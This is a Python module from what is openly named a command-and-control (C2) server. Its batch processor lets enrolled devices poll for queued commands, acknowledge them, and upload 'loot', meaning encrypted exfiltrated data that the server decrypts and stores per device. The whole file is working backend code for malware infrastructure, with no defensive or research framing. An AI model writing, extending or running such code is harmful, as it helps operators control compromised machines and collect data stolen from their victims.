import uuid
import hashlib
import logging
from datetime import datetime

from extensions import db
from models import Device, CommandQueue, Loot
from validation import as_str, as_int, as_bool, valid_uuid4, valid_data_type
from config import Config

logger = logging.getLogger("C2-Batch")

MAX_BATCH_BYTES = 8 * 1024 * 1024


class BatchOp:
    name: str = ""

    def __init__(self, op_id: str, args: dict):
        self.op_id = op_id
        self.args = args

    def idempotency_key(self) -> str:
        return hashlib.sha256(
            f"{self.name}:{self.op_id}".encode()).hexdigest()


class BatchProcessor:
    def __init__(self, device: Device, strict: bool = False):
        self.device = device
        self.strict = strict
        self.results: list = []
        self.seen_idempotency: set = set()

    def process(self, ops: list) -> tuple:
        if len(ops) > Config.MAX_BATCH_OPS:
            return False, [{"err": "too_many_ops"}]

        total_bytes = 0
        parsed: list = []
        for raw in ops:
            if not isinstance(raw, dict):
                return False, [{"err": "invalid_op"}]
            name = as_str(raw.get("op"), 32)
            op_id = as_str(raw.get("op_id"), 36)
            args = raw.get("args", {})
            if not name or not op_id or not isinstance(args, dict):
                return False, [{"err": "invalid_op_shape"}]
            if not valid_uuid4(op_id):
                return False, [{"err": "invalid_op_id"}]
            op = BatchOp(op_id, args)
            op.name = name
            parsed.append(op)
            total_bytes += len(str(args))
            if total_bytes > MAX_BATCH_BYTES:
                return False, [{"err": "batch_too_large"}]

        for op in parsed:
            err = self._validate(op)
            if err:
                return False, [{"op_id": op.op_id, "err": err}]

        for op in parsed:
            key = op.idempotency_key()
            if key in self.seen_idempotency:
                self.results.append({"op_id": op.op_id, "status": "duplicate"})
                continue
            self.seen_idempotency.add(key)
            try:
                result = self._execute(op)
                self.results.append({"op_id": op.op_id, "status": "ok",
                                     "result": result})
            except Exception as e:
                logger.exception("batch op %s failed", op.op_id)
                self.results.append({"op_id": op.op_id, "status": "error",
                                     "err": str(e)[:128]})
                if self.strict:
                    raise
        return True, self.results

    def _validate(self, op: BatchOp):
        if op.name == "ack":
            if not valid_uuid4(op.args.get("delivery_id", "")):
                return "invalid_delivery_id"
            if not valid_uuid4(op.args.get("command_id", "")):
                return "invalid_command_id"
        elif op.name == "report":
            if not valid_data_type(op.args.get("type", "")):
                return "invalid_type"
            if not isinstance(op.args.get("data"), str):
                return "invalid_data"
        elif op.name == "poll":
            pass
        else:
            return f"unknown_op:{op.name}"
        return None

    def _execute(self, op: BatchOp) -> dict:
        if op.name == "ack":
            return self._exec_ack(op)
        elif op.name == "report":
            return self._exec_report(op)
        elif op.name == "poll":
            return self._exec_poll(op)
        raise ValueError(f"unknown op: {op.name}")

    def _exec_ack(self, op: BatchOp) -> dict:
        delivery_id = op.args["delivery_id"]
        command_id = op.args["command_id"]
        row = CommandQueue.query.filter_by(
            device_id=self.device.id, delivery_id=delivery_id,
            command_id=command_id,
        ).with_for_update().first()
        if row is None:
            raise ValueError("no_such_delivery")
        row.status = "acked"
        row.acked_at = datetime.utcnow()
        row.result_status = as_str(op.args.get("result_status", "ok"), 32)
        return {"acked": delivery_id}

    def _exec_report(self, op: BatchOp) -> dict:
        from crypto_layer import decrypt_loot_raw
        from app import _device_dek
        blob = op.args["data"]
        data_type = op.args["type"]
        compressed = as_bool(op.args.get("compressed", False)) or False
        dek = _device_dek(self.device)
        raw = decrypt_loot_raw(dek, self.device.id, blob)
        if raw is None:
            raise ValueError("decrypt_failed")
        if compressed:
            import zstandard as zstd
            raw = zstd.ZstdDecompressor().decompress(raw)
        import hashlib as _h
        digest = _h.sha256(raw).hexdigest()
        loot = Loot(
            device_id=self.device.id, data_type=data_type,
            ciphertext=blob, content_sha256=digest,
            size_bytes=len(raw), dek_epoch=self.device.dek_epoch,
            compressed=compressed,
        )
        db.session.add(loot)
        return {"size": len(raw)}

    def _exec_poll(self, op: BatchOp) -> dict:
        from datetime import timedelta
        now = datetime.utcnow()
        queued = CommandQueue.query.filter_by(
            device_id=self.device.id, status="queued"
        ).order_by(CommandQueue.created_at.asc()).with_for_update().first()
        if queued is None:
            return {"cmd": None}
        delivery_id = str(uuid.uuid4())
        seq = self.device.ratchet_srv2dev
        self.device.ratchet_srv2dev = seq + 1
        queued.status = "delivered"
        queued.delivery_id = delivery_id
        queued.delivered_at = now
        queued.ratchet_seq = seq
        queued.expires_at = now + timedelta(
            seconds=Config.DELIVERY_TIMEOUT_SECONDS)
        return {"delivery_id": delivery_id,
                "command_id": queued.command_id, "ratchet_seq": seq}
